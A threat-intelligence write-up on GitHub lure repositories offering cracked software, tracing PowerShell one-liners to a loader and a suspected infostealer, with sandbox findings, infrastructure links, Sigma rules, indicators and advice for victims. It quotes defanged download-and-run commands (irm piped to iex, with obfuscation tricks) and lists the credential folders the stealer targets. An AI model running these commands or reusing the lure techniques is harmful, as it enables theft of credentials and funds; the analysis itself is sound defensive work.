# Cracked-Software Lures on Aged GitHub Accounts Lead to a Suspected Infostealer via PowerShell One-Liner

Category: infrastructure-setup-patterns  
Published: 2026-11-20  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/windows-defender-cc-lure-repos

A GitHub page seems to offer a free copy of paid software and asks visitors to paste one line into PowerShell. On the devtools8[.]lol chain, the one I followed most closely, that line starts a loader script, which downloads an archive and an unpacker, and in the sandbox a program from the archive started about six seconds after the loader. From its code I take that program to be an information stealer built to take browser logins and cookies, wallet data, password-manager data and the folders where developers keep keys and passwords.

About 600 lure repositories are in the indicator file, and between them their commands name about a dozen hosts. The drawing shows the devtools8[.]lol chain, and I also read the program of one other chain, quickrun31[.]cc. Four more hosts, windows-defender[.]cc among them, handed out the first script of the [encrypted PowerShell kit](../encrypted-powershell-kit/), which I read from copies in public scans. For powershell[.]lat and fastpkg64[.]cc I read the loader scripts from public scans but not their archives, so what those lures deliver is open.

![hand\-drawn diagram from a github readme to the visitor\'s computer and two servers and then dashed lines to three places that hide the server address](images/0ad10a8cc030.png)

*The devtools8\[\.\]lol chain\. The sandbox run started at the loader and showed steps 3 and 4\. Dashed parts were read from the code*

## The lure

I found these repositories in November and December 2026. This README belongs to the devtools8[.]lol lure:

![readme of a fake pdf program with a powershell command and four specification lines and a paragraph about pausing real\-time protection marked](images/ffbbe81ad744.png)

*The devtools8\[\.\]lol lure on 2026\-11\-30\. \(1\) The command\. \(2\) The request to pause the antivirus\. \(3\) Four stock labels\. The host is not defanged\, don\'t open it*

Its troubleshooting part tells the visitor to pause real-time antivirus protection and run the setup again. The windows-defender[.]cc lures that I read also ask for an administrator terminal, and so does the git-software[.]cc repository.

The windows-defender[.]cc lure below names another product and has the same four labels, for distribution type, platform, file size and "mirror sync", with some different values. It calls itself a "pre-activated, free setup", but the repository holds none of the software. It has one file and one commit, and its topic tags are stuffed with search phrases.

![github repository with its single readme file and a long column of topic tags and four specification lines marked](images/5e173ed35805.png)

*A windows\-defender\[\.\]cc lure on 2026\-11\-30\. \(1\) The only file\. \(2\) Topic tags full of search phrases\. \(3\) The same four labels*

A few lure repositories carry no command and point to the owner's GitHub Pages site. The case [github-lure-page-hops](../github-lure-page-hops/) describes repositories of this kind.

## The command

Seven example repositories, each for a different host, carried these commands when they were captured on 2026-11-30 (defanged here):

```
&(gal ie*) (irm devtools8[.]lol/j2sj9blzc)
irm hxxps://windows-defender[.]cc/updater/Fix.ps1 | &(gcm i*x)
irm "hxxps://git-software[.]cc/ps/Setup.ps1" | &(gcm i*x)
irm hxxps://ps-ps[.]cc/powershell/Loader.ps1 | iex
irm hxxps://power-shell[.]cc/powershell/Loader.ps1 | Invoke-Expression
iex (irm ("monolit" + "[.]sbs"))
iex (irm ("powershell" + "[.]lat"))
```

All of them download a text with `irm` and run it as PowerShell with `iex`. The wildcards in `gcm i*x` and `gal ie*` find the `iex` alias, so the word itself never appears in those two forms, and the last two commands split the host name in two, so it never appears as one string.

## The attack

I submitted the loader script from devtools8[.]lol, retrieved on 2026-11-18, to the public Triage sandbox, where it ran on Windows 10 and Windows 11 with the same steps in the same order. The runs start at the script and not at the README command. The process list below is from the Windows 10 run.

![triage sandbox page with five processes\, powershell and two curl downloads and the unpacker and the program](images/3eb27ef393c4.png)

*Process list of the public Triage run on Windows 10\, numbered as in the text\. Archive password covered\. Don\'t open the addresses*

1. PowerShell runs the loader script.
2. curl downloads a password-protected archive from toolget2[.]lol.
3. curl downloads an unpacker from the same host.
4. The unpacker opens the archive with its password into a folder under `%LOCALAPPDATA%`.
5. The program from the archive starts at about 6.3 seconds and exits at about 10.1 seconds.

Going by its code, the loader also deletes the archive and the unpacker afterwards.

Triage recorded no network traffic from the program and no child process, and none of its file-write or persistence signatures fired. The program's memory dumps point strongly to one of its anti-VM checks firing and sending it to a routine that sleeps a few seconds and exits. This is that routine, in a memory dump the sandbox saved:

![radare2 disassembly with three lines marked that turn a mixed number into a pause of 2000 to 9999](images/e452b1b35106.png)

*Disassembly at 0x1400274a8 in the memory dump from the public Triage run\, with the lines that work out the pause marked*

The marked lines cut a number mixed from the system uptime and the process id down to 0 to 7,999 and add 2,000, which I read as a pause of 2 to 10 seconds. The call and the jump that follow have no names in a memory dump, and I take the call as the sleep and the jump as the exit, with the exit code set to 0 in between (`xor ecx, ecx`). If that is right, the exit code looks like a normal finish and gives no sign that a check made the program quit.

## The payload

The program checks for virtual machines, analysis tools and ten interface languages. Among the tools it looks for are `x64dbg.exe`, `ida64.exe`, `ghidra.exe`, `fakenet.exe` and `joeboxcontrol.exe`. It also checks for user or computer names such as `sandbox`, `malware`, `johndoe` and `cuckoo`, which it stores only as hashes, and I got the names by trying likely ones until one matched.

It keeps 1,476 pieces of its text encrypted. Once I had decrypted them from memory dumps, they showed that the program is built to take browser logins and cookies, data of about 90 wallet products and password-manager data. It also looks for the places where developers keep keys and passwords, such as `.env` files and the folders `.ssh` (SSH keys), `.aws` (AWS access) and `.kube` (Kubernetes access).

![editor with eighteen lines of decrypted text where the env and ssh and aws and kube entries are marked](images/a159b498867b.png)

*Part of the program\'s decrypted text\, opened in an editor\. The notes in pink were added*

Its task list has the fields `action`, `dl`, `dest`, `cmdline`, `hidden` and `elevate`, which suggests that it can download and run further tasks.

The program's server address is hidden in three encrypted places, which are a value inside the program, a telegra[.]ph page and a smart contract on the Polygon blockchain. One key opens all three, and for this build they give the same address. The cipher is AES-256 in CBC mode, and the first 16 bytes of each value are the starting block (IV), so CyberChef can open the value from the contract.

![cyberchef with an aes decrypt recipe and a hexadecimal input and the server address as output](images/c50dcc1e4b81.png)

*CyberChef with the value from the first build\'s contract\. \(1\) The encrypted value\. \(2\) The server address\, defanged by the recipe\. The key is covered*

A second build, delivered from quickrun31[.]cc on 2026-11-20, has a key, a page and a contract of its own. That the two builds are one family is my reading of their code.

| Build | Page | Contract | Server |
|---|---|---|---|
| First, from the devtools8[.]lol chain | telegra[.]ph/Clear-ridge-11-10 | 0x1ee6A331881102B84d2DebdD5eefd2E591a65f14 | meta3[.]grovestack[.]one:443 |
| Second, from quickrun31[.]cc | telegra[.]ph/Canvas-grove-11-19 | 0x45a7B8fAec623508bd68be535Cc7618f283ddB48 | log[.]travelvault[.]today:443 |

Because the page and the contract sit outside the program, a changed value there could point it to a new server without a new program. Those of the first build were unchanged on 2026-11-20, and on 2026-12-09 the page and the contract of each build still gave the server in the table.

### Possible family

I think the first build is probably a newer build of REVSTEALER, the stealer that Elastic Security Labs described on 2026-09-02, but I wouldn't call it confirmed. The table sets Elastic's description beside what I found in the code, and the row-by-row pairing is mine.

| Trait | Elastic on REVSTEALER | This sample, from the static read |
|---|---|---|
| Packing | VMProtect in most samples | A protector that looks like VMProtect |
| Regional kill switch | Language and keyboard layout | Both interface languages must match. No keyboard-layout check was reported in the kill switch, though a GetKeyboardLayout call is listed under system inventory |
| Sandbox scoring | Ten weighted checks, quits at a score of 7 | Seven scored checks with a threshold of 7, plus four hard checks |
| Name blacklists | Compared by what Elastic calls a custom FNV-1a hash | FNV-style hash with a non-standard multiplier |
| Polygon contract | Holds an AES-encrypted fallback server address | Holds an AES-encrypted server address |
| telegra[.]ph page | Not mentioned | Present |
| Chrome app-bound encryption | Bypass using a debugger and a hardware breakpoint | Strings for the app-bound key, bypass method not established |
| End-of-file marker | A 16-byte marker triggers a prompt for a random six-character token | Checks its own last 16 bytes and, on a fixed marker, shows a "Verification" window with a random six-character code to type back |

Elastic explains the marker as a watermark on raw payloads that discourages passing around unprotected copies and never triggers in packed builds. The sample here is packed and doesn't end in the marker, so I infer that no window appeared in the sandbox run. That would fit if this is the same family, but I could not confirm the purpose for this sample.

Elastic's public YARA file didn't match the unpacked image or the packed file either. Four of its five rules are written for REVSTEALER's add-on modules, so the miss neither confirms nor excludes the family.

### Samples

| File | Type | Size in bytes | sha256 |
|---|---|---|---|
| loader at devtools8[.]lol/j2sj9blzc | PowerShell loader script | 14,841 | fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec |
| 67q65idtq.rar | password-protected archive served by toolget2[.]lol | 3,286,078 | df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b |
| bh3xm14ke1.exe | the first build as delivered, packed and self-signed | 3,460,200 | 9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c |
| l1d2va.rar | password-protected archive served by quickrun31[.]cc on 2026-11-20 | not recorded | 8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334 |
| pt12owjk2s.exe | the second build as delivered from quickrun31[.]cc, packed | 2,622,928 | 9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576 |
| loader at monolit[.]sbs | PowerShell loader script, retrieved 2026-11-18 | 4,819 | 75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d |
| macOS program from appget29[.]tools | universal Mach-O, fetched and run by Triage | 811,040 | eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f |

The table leaves out the unpacker on purpose. It is reported to be a genuine, stock UnRAR build and is the same on all three hosts, so its hash alone is a weak indicator.

## Other chains

| Host | Findings |
|---|---|
| quickrun31[.]cc | Ran in Triage in the same order. Archive and unpacker came from the host itself, and the program started svchost.exe. On a static read the program looks like a newer build of the same family |
| pkgsetup[.]cc | Ran in Triage with the same steps, svchost.exe included. The program has not been read |
| monolit[.]sbs | The loader was never run in a Windows sandbox, and in a Linux sandbox it stopped at its own check for Windows 10 or later. An earlier read of its body, not re-checked since, says it takes its archive from a file-sharing link and its unpacker from a GitHub release on another machine-made account. The archive password reads as powershell[.]lat with one letter dropped and XX in place of the dot |
| pkgload2[.]tools | The script was retrieved once and is written to download an archive from the same host. The archive was not retrieved |
| appget29[.]tools | Appears only as the second, macOS command in at least five quickrun31[.]cc lures. Three lures with this command are from 2026-11-17. In a public macOS sandbox the file profiled the machine and showed a fake "System Settings" password prompt |
| ps-ps[.]cc, power-shell[.]cc | Public scans recorded the loader of trust-soft[.]cc on ps-ps[.]cc from 2026-10-05 to 2026-10-21 and on power-shell[.]cc on 2026-10-19, and the page about the [encrypted PowerShell kit](../encrypted-powershell-kit/) describes the script it fetches. Later that month both had a loader with ten layers of encryption, which asks power-shell[.]cc for the second script. A public scan that asked for that script on 2026-10-24 got a 403. On 2026-11-20 power-shell[.]cc returned nothing to Triage, and ps-ps[.]cc did not resolve |
| git-software[.]cc, windows-defender[.]cc | Public scans hold the first script of the same kit for both, from 2026-11-01 and from 2026-11-09. Each asks its own host for a second script, which refused the public scans with a 403. The names did not resolve on 2026-11-20, but on 2026-12-24 windows-defender[.]cc answered again |
| powershell[.]lat | A public scan of 2026-11-10 holds the script. Its archive was not read. The name did not resolve on 2026-11-20 |
| fastpkg64[.]cc | Named in the command of a README created on 2026-11-26. A public scan of 2026-11-30 holds the script. Its archive was not read |
| bloodcheats[.]biz | Linked by four READMEs on 2026-12-01, outside a command. Its front page is a storefront for game cheats with Download buttons. No archive or program file was requested while it loaded, and none was retrieved |

Others had written up these lures earlier. The researcher Zero-winter described fake cracked-software repositories with bought stars on 2026-09-04, and from 2026-10-05 a daily trending-repository scanner (wenxiu216/github-scout) printed lure READMEs from this campaign. Zero-winter's post also describes the encrypted PowerShell kit on github-software[.]su, an earlier host with the same script path as ps-ps[.]cc and power-shell[.]cc. HiLleywyn/ward reports a different chain for git-software[.]cc.

## Infrastructure

### Hosts

The counts are as of 2026-11-30, and some of the counted repositories are not in `indicators.csv`. The earliest date is the first commit where it is known and the last push otherwise. The online column counts only repositories whose status is known, and the last column gives the day a copy of the loader script was retrieved, was fetched in a Triage run or was first stored by a public scan.

| Host | Registered | Registrar | Repos | Earliest | Last known online | Loader |
|---|---|---|---|---|---|---|
| ps-ps[.]cc | 2026-09-28 | NiceNIC | 206 | 2026-10-01 | 203 of 206 | in a public scan, 2026-10-05 |
| monolit[.]sbs | 2026-11-11 | Hosting Concepts | 139 | 2026-10-30 | 76 of 136 | 2026-11-18 |
| quickrun31[.]cc | 2026-11-10 | Dynadot | 35 | 2026-11-12 | 0 of 35 | in Triage, 2026-11-20 |
| power-shell[.]cc | 2026-10-14 | NiceNIC | 34 | 2026-10-18 | 34 of 34 | in a public scan, 2026-10-19 |
| windows-defender[.]cc | 2026-11-04 | NiceNIC | 23 | 2026-11-08 | 7 of 23 | in a public scan, 2026-11-09 |
| pkgload2[.]tools | 2026-11-22 | Dynadot | 3 | not known | not known | 2026-11-26 |
| fastpkg64[.]cc | 2026-11-25 | Dynadot | 3 | not known | not known | in a public scan, 2026-11-30 |
| devtools8[.]lol | 2026-10-10 | Dynadot | 1 | 2026-11-06 | 1 of 1 | 2026-11-18 |
| powershell[.]lat | 2026-10-26 | NameSilo | 1 | 2026-11-01 | 1 of 1 | in a public scan, 2026-11-10 |
| git-software[.]cc | 2026-10-28 | NiceNIC | 1 | 2026-11-04 | 1 of 1 | in a public scan, 2026-11-01 |
| pkgsetup[.]cc | 2026-11-18 | Dynadot | 1 | 2026-11-21 | 0 of 1 | 2026-11-26 |
| toolget2[.]lol | 2026-11-02 | Dynadot | 1 | 2026-11-03 | 1 of 1 | in a public scan, 2026-11-04, not read |
| appget29[.]tools | 2026-11-15 | Dynadot | 0 | not known | not known | in Triage, 2026-11-20 |

The toolget2[.]lol repository already gave GitHub's 404 page on 2026-11-30, and its last recorded status is older than that. pkgload2[.]tools also appears as the macOS command in lures for pkgsetup[.]cc. For the two .tools names the public registration service gave no record on 2026-12-11.

At least five monolit[.]sbs repositories first named powershell[.]lat and were switched on 2026-11-11, the day monolit[.]sbs was registered. Most of the monolit[.]sbs lures that were online on 2026-11-20 had their last commit on 2026-11-11, so the switch probably happened in those too. The switch is why the earliest date for monolit[.]sbs is older than the domain.

### Links

Nameservers, addresses and public scans on urlscan.io link many of these hosts, and the links fall into two groups.

![hand\-drawn board of two pairs of overlapping boxes with hosts grouped by nameservers and loader script and web page](images/b70ee8aebc42.png)

*Links found between hosts\. A link does not prove one owner\, and the boxes show only the links described in the text*

- **spicas[.]top nameservers.** On 2026-12-22 ps-ps[.]cc, git-software[.]cc and windows-defender[.]cc shared coral[.]spicas[.]top and harbor[.]spicas[.]top. A host in [encrypted-powershell-kit](../encrypted-powershell-kit/) used them too, and they could belong to a provider or to the actor. Public scans from November show all three hosts on 109.238.86[.]133, an address that dozens of other sites used too. On 2026-12-24 windows-defender[.]cc answered from 85.193.69[.]72 and 185.7.214[.]205, where hosts of the same kit stood in December.
- **Same loader script.** A public scan of 2026-09-21 recorded a loader script on trust-soft[.]cc that is the same, byte for byte, as on ps-ps[.]cc from 2026-10-05 and on power-shell[.]cc on 2026-10-19. It asks trust-soft[.]cc for the next script, which the case [encrypted-powershell-kit](../encrypted-powershell-kit/) describes.
- **Cloudflare nameservers.** The pair adaline[.]ns[.]cloudflare[.]com and drake[.]ns[.]cloudflare[.]com serves devtools8[.]lol, toolget2[.]lol, quickrun31[.]cc, pkgsetup[.]cc and fastpkg64[.]cc, and also the two stealer servers. appget29[.]tools used the pair on 2026-11-20.
- **Same web page.** Public scans recorded the same main document, byte for byte, on appget29[.]tools, fastpkg64[.]cc, pkgload2[.]tools and quickrun31[.]cc, and also on appkit69[.]lol, 192.162.199[.]246 and 192.162.199[.]249, though the match alone does not show that the last three delivered anything. The document was also recorded on appload19[.]tools, a host of [fake-ai-plugin-clickfix](../fake-ai-plugin-clickfix/), and 192.162.199[.]249 also carried the page of pkgsetup[.]cc.

Eight of the fourteen names, the thirteen in the table and bloodcheats[.]biz, still answered with an address on 2026-12-11. power-shell[.]cc was on 196.251.107[.]72, where public scans show only hosts of this case and of the encrypted PowerShell kit, and bloodcheats[.]biz on 45.128.234[.]8, an address that other sites may use too. By 2026-12-22 pkgsetup[.]cc, quickrun31[.]cc and powershell[.]lat were on hold at their registrars.

### Wallet

One wallet created the contracts of both builds. By 2026-11-19 it had created 185 similar contracts since 2026-10-08, on almost every day, and it went on creating them after that date.

![bar chart of new contracts per day from 8 october to 19 november 2026 with two days marked](images/3d2a0977e5a8.png)

*Contracts the wallet created per day up to 19 November 2026\, from the public chain record\. The days of the two builds\' contracts are orange*

Only some of the contracts have been tied to a malware build, so it is my inference that all of them serve malware in this way. The case [fake-desktop-app-share-links](../fake-desktop-app-share-links/) describes four more builds whose contracts came from this wallet.

A sibling build from toolget2[.]lol was analysed first by Ethan Kawley (GitHub repository Ethan-Ka/toolget2-malware-analysis, 2026-11-03). Its contract comes from the same wallet, and Kawley reported its server as scheduler[.]echoform32[.]club, which I did not verify. Kawley calls the family unconfirmed and treats REVSTEALER as a low-to-medium-confidence lead, noting that a different wallet created the contract in Elastic's report.

### Accounts

Most of the lure repositories recorded before 2026-12-24 sit on GitHub accounts created in batches in June, August and September 2026. Each account got one placeholder repository and was then left alone. From 2026-10-01 at the latest the lure README began to appear on these accounts, either in the placeholder or in a second repository beside it.

![two repositories of one github account with the lure in a red box and the date of the older one marked](images/15dca3c967f8.png)

*Repositories of one lure account\, captured on 2026\-11\-20\. \(1\) The older repository\, last updated on June 10 as the page shows it*

The owners of the windows-defender[.]cc lures recorded before 2026-12-24 were all created on one day in June 2026, and the owners of a group of quickrun31[.]cc lures on one day in November 2026. From the creation times I infer that one party created the accounts in batches, though I checked the times account by account for only some of the batches.

Accounts like these have also carried a different lure kit on other hosts, so the host in the command shows whose lure a repository holds, and the account does not. Of the repositories added on 2026-12-24, 78 are forks, and their owners may only have copied a lure.

Sets of newly created accounts starred these lures in bursts, so a high star count is no sign of real users.

## Recap

1. A GitHub README that seems to offer paid software for free asks for one line in PowerShell and suggests pausing the antivirus if the setup is blocked.
2. The line runs a loader script from a delivery host such as devtools8[.]lol.
3. The loader downloads a password-protected archive and an unpacker, from toolget2[.]lol in this chain.
4. The unpacker opens the archive under `%LOCALAPPDATA%` and the program inside starts.
5. The program, a suspected infostealer, checks for analysis machines and is built to find its server through a stored value, a telegra[.]ph page or a Polygon contract.

The sandbox runs started with the loader script and showed steps 3 and 4, while step 5 comes from the code and the memory dumps.

## Detection

These rows come from the README commands, public scans, the public Triage runs and the code of the two stealer builds. Values marked "from the code" were not seen in a run, and addresses are defanged, so take the brackets out before a search.

### Endpoint artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `irm` with its answer piped into `&(gcm i*x)`, or `&(gal ie*)` in front of `(irm` |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `irm` with a host joined from quoted pieces, such as `("monolit" + "[.]sbs")` |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `irm` with `/powershell/Loader.ps1`, `/updater/Fix.ps1`, `/updater/KB5062087.ps1`, `/ps/Setup.ps1` or `/ps/Update.ps1`. The first path also comes with a plain `iex` or `Invoke-Expression` |
| Sysmon | 1 | `ParentImage`, `Image`, `CommandLine` | `powershell.exe` starting `curl.exe` with `-o` and a file in `\AppData\Local\Temp\SetupCache954\` |
| Sysmon | 11 | `TargetFilename` | `67q65idtq.rar` and `qx036q.exe` in `\AppData\Local\Temp\SetupCache954\` |
| Sysmon | 1 | `Image`, `CommandLine` | `qx036q.exe`, the unpacker, with `x -y -idq -p` and a `.rar` file |
| Sysmon | 1 | `Image` | `\AppData\Local\SetupCache954\bh3xm14ke1.exe` |
| Sysmon | 1 | `ParentImage`, `Image` | `pt12owjk2s.exe` starting `svchost.exe` |
| Sysmon, set to record SHA-256 | 1 | `Hashes` | `9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c` or `9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576` |
| Defender Operational | 5001 | none, the event itself | Real-time protection switched off shortly before one of the rows above |
| macOS file system | none | SHA-256 | `eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f` |

### Network artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| Sysmon | 22 | `Image`, `QueryName` | `powershell.exe` or `curl.exe` asking for a delivery host listed under Indicators |
| Sysmon | 22 | `QueryName` | `meta3[.]grovestack[.]one` or `log[.]travelvault[.]today`, from the code |
| Web proxy that reads encrypted traffic | none | URL | `telegra[.]ph/Clear-ridge-11-10` or `telegra[.]ph/Canvas-grove-11-19`, from the code |
| Web proxy that reads encrypted traffic | none | Request body | `0x1ee6A331881102B84d2DebdD5eefd2E591a65f14` or `0x45a7B8fAec623508bd68be535Cc7618f283ddB48` in any letter case, from the code |

### Repository artifacts

| Where | What to match |
|---|---|
| README | `irm` together with `&(gcm i*x)`, `&(gal ie*)` or a host in two quoted pieces |
| README | Labels for distribution type, platform, file size and "mirror sync" beside a PowerShell command |
| README | A request to pause real-time protection and run the setup again |

### Sigma rules

Downloaded Text Run Through a Wildcard Command Lookup, for the first endpoint row. I ran it over the text of the 15 collected commands. It matches the five that hide `iex` behind a wildcard and none of 8,011 ordinary PowerShell scripts.

```yaml
title: Downloaded Text Run Through a Wildcard Command Lookup
id: f79eb162-a46a-4c94-bb1b-785414cf26b8
status: experimental
description: |
    A script block downloads with the REST download command of PowerShell and runs a command that it finds with a wildcard.
    The letters beside the wildcard fit the command that runs text, so the whole name of that command never appears.
author: LOLHub
date: 2026-12-26
license: CC-BY-4.0
tags:
    - attack.execution
    - attack.stealth
    - attack.t1059.001
    - attack.t1204.004
    - attack.t1027.010
    - lolhub.readme-paste-trap
    - groundwork.windows-defender-cc-lure-repos
    - groundwork.fake-ai-plugin-clickfix
logsource:
    product: windows
    category: ps_script
    definition: PowerShell script block logging must be switched on (event 4104)
detection:
    selection_lookup:
        ScriptBlockText|re|i: '&[^!-~]*\([^!-'')-~]*(gcm|gal|Get-Command|Get-Alias)[^!-~]'
    selection_name:
        ScriptBlockText|re|i:
            - '&[^\w&]*g[aec][a-z-]+[^!$-&(-~]+i[eknoprsvx-]*([*?]|\[[^\]]+\])[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!$-&(-~]+([*?]|\[[^\]]+\])[eikopr][-eiknoprsx][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!$-&(-~]+([*?]|\[[^\]]+\])(nv|vo|s[is]|xp|-e)[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!$-&(-~]+([*?]|\[[^\]]+\])[eiknoprsvx-]?([*?\[][*?\[\]eiknoprsvx-]*)?[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+i[eknoprsvx-]*([*?]|\[[^\]]+\])[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])[eikopr][-eikn][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])[eikopr][oprsx][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])(nv|vo|s[is])[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])(xp|-e)[*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+([*?]|\[[^\]]+\])[eiknoprsvx-]?[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+[*?][eiknoprsvx-]?[*?\[][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
            - '&[^\w&]*g[aec][a-z-]+[^!-~]\W*[adlnv][a-z]*[^!$-&(-9;-~]+\[[^\]]+\][eiknoprsvx-]?[*?\[][*?\[\]eiknoprsvx-]*[^!$-&(*-~]'
    selection_piped:
        ScriptBlockText|re|i: '\b(irm|Invoke-RestMethod)\b[^;\r\n]*\|[^!-~]*&[^!-~]*\('
    selection_first:
        ScriptBlockText|re|i: '&[^!-~]*\([^)\r\n]*\)[^;|\r\n]*\b(irm|Invoke-RestMethod)\b'
    condition: selection_lookup and selection_name and (selection_piped or selection_first)
falsepositives:
    - Training, test and hunting scripts that hold this trick as text
    - Scripts that look up another command with a wildcard and a few letters that fit too
    - Long scripts that download, call a command they looked up by its full name, and list files with a wildcard in another called bracket
level: medium
```

PowerShell Download From an Address Glued From Quoted Pieces, for the second endpoint row. I ran it over the same 15 commands. It matches the four that glue the address from quoted pieces and none of 8,011 ordinary PowerShell scripts.

```yaml
title: PowerShell Download From an Address Glued From Quoted Pieces
id: 410d6b61-7d51-457b-b70a-98a752989c91
status: experimental
description: |
    The address given to the REST download command is written as quoted pieces joined with a plus sign, so the host never appears as one string.
    An opening piece that holds a variable is left out.
author: LOLHub
date: 2026-12-26
license: CC-BY-4.0
tags:
    - attack.execution
    - attack.stealth
    - attack.t1059.001
    - attack.t1027
    - lolhub.readme-paste-trap
    - groundwork.windows-defender-cc-lure-repos
logsource:
    product: windows
    category: ps_script
    definition: PowerShell script block logging must be switched on (event 4104)
detection:
    selection:
        ScriptBlockText|re|i: '\b(irm|Invoke-RestMethod)\b\s*(-Uri\s+)?\(?\s*["''][^"''$\r\n]*["'']\s*\+\s*["'']'
    condition: selection
falsepositives:
    - Scripts that join a fixed base address and a fixed path
level: medium
```

## Defense

**If you ran the command on Windows**

- Take the computer off the network, and assume that browser logins and cookies, wallet data, password-manager data and the contents of `.ssh`, `.aws`, `.kube` and `.env` may have been taken. The programs from the devtools8[.]lol and quickrun31[.]cc chains were built to take them, and I did not verify what most of the other hosts deliver. For ps-ps[.]cc, power-shell[.]cc, git-software[.]cc and windows-defender[.]cc see also the page about the [encrypted PowerShell kit](../encrypted-powershell-kit/).
- From a different device that you trust, change the passwords saved in the browser and the password manager, and sign out every other session.
- Move any funds held in a wallet on that computer to a new wallet set up on a clean device.
- Replace every key and password kept in the `.ssh`, `.aws`, `.kube` and `.env` folders and files on that computer.
- Reinstall Windows, because the program's task list suggests it can download and run further tasks.

**If you ran the macOS command and typed your password into a "System Settings" prompt**

- Change that password from a different device, and treat the Mac as compromised until it has been reinstalled.

**For defenders**

- Search DNS, proxy and firewall logs for the hosts in the indicator list, including the delivery hosts whose downloads I did not read. For a host with the role "host with the same page", a connection alone does not show an infection.
- Block the two telegra[.]ph pages and watch for calls to the two Polygon contracts, and leave the services themselves open.
- Do not read a quiet sandbox run or a normal exit code as a clean result, because the program checks for analysis machines and seems to exit with code 0 when a check makes it quit.
- Report the repositories in the `lure_repo` rows to GitHub, and tell users that a README asking them to paste a PowerShell command and pause their antivirus is a warning sign.

## Unknowns

I found no figure for how many people ran any of these commands. The closest one is the download counter of the unpacker that the monolit[.]sbs loader is written to fetch, which showed 48 downloads in its first 17 hours or so when it was read on 2026-11-18. Researchers fetch these files too, so a download is not a confirmed victim. GitHub shows page views only to people with write access.

I did not establish whether the contract can be changed. The family of the pkgsetup[.]cc program is open, and so are the family of the macOS file and what that file takes after the password prompt.

The loader's comments are in Russian, which is not reliable evidence of who wrote it. The accounts could have been made for this campaign and shelved, or made by someone else and acquired later. I name none of the accounts that starred the lures, because it is unclear who controls them, and I attribute nothing in this case to a person or group.

## Notes

- The `lure_repo` rows are the GitHub repositories carrying the lure, and `indicators.csv` has the latest status for every row that was checked again after 2026-11-30. They are evidence and a takedown list, and they say nothing about who owns the accounts.
- The `lure_commit_author` rows give the author address on the earliest commit that added the lure command. If the account was taken over, the address belongs to the victim. These rows do not show who runs the lures and they are not a list of malicious senders.
- The `deployer_wallet` row has kit scope, and the wallet may belong to one operator or to a service used by many.
- The `third_party_c2` row, scheduler[.]echoform32[.]club, was reported by Ethan Kawley.

## Indicators

You can find all 954 indicators for this case in [indicators.csv](indicators.csv).

| Indicator | Type | Role |
| --- | --- | --- |
| `meta3[.]grovestack[.]one` | domain | stealer command-and-control host |
| `log[.]travelvault[.]today` | domain | stealer command-and-control host |
| `scheduler[.]echoform32[.]club` | domain | command-and-control host (third-party report) |
| `windows-defender[.]cc` | domain | delivery host |
| `monolit[.]sbs` | domain | delivery host |
| `devtools8[.]lol` | domain | delivery host |
| `power-shell[.]cc` | domain | delivery host |
| `powershell[.]lat` | domain | delivery host |
| `ps-ps[.]cc` | domain | delivery host |
| `git-software[.]cc` | domain | delivery host |
| `quickrun31[.]cc` | domain | delivery host |
| `appget29[.]tools` | domain | delivery host |
| `pkgsetup[.]cc` | domain | delivery host |
| `pkgload2[.]tools` | domain | delivery host |
| `fastpkg64[.]cc` | domain | delivery host |
| `bloodcheats[.]biz` | domain | delivery host |
| `toolget2[.]lol` | domain | delivery host \| next-stage host |
| `appkit69[.]lol` | domain | host with the same page |
| `192.162.199[.]246` | IP address | host with the same page |
| `192.162.199[.]249` | IP address | host with the same page |
| `trust-soft[.]cc` | domain | host with the same page |
| `hxxps://telegra[.]ph/Clear-ridge-11-10` | URL | dead-drop page |
| `hxxps://telegra[.]ph/Canvas-grove-11-19` | URL | dead-drop page |
| `0x1ee6A331881102B84d2DebdD5eefd2E591a65f14` | contract address | dead-drop smart contract |
| `0x45a7B8fAec623508bd68be535Cc7618f283ddB48` | contract address | dead-drop smart contract |
| `0x8bAddf058D11005360900a0542484eE446F2d494` | wallet address | contract deployer wallet |

